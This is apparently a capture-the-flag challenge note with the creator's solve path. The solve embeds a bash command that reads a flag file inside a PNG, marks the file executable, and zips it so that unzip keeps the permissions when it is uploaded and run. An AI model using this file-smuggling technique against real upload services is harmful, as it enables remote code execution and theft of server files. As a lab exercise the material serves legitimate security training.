This challenges expects the solver to exploit the way bash parses files during execution in order to smuggle a payload via files. Further, to make this challenge harder solvers must also abuse the fact that `unzip` maintains file permissions to have the executable bit set.

Creator solve path:
- Download <https://github.com/Skelmis/PCRT-3> and create a poc: `python PCRT.py -i image.png -o solve.png -p "\ncat '/code/flag.txt'\n"`
- Set the executable bit `chmod +x solve.png`
- Zip it via `zip solve.zip solve.png`
- Upload the `solve.zip` file to the site

If done correctly, the following should be returned:
```text
Output per line is per file
File `/code/uploads/solve.png` returned `kawaiicon{TEST}`
```

Further reading on this exists here: <https://skelmis.co.nz/posts/file-faking/>
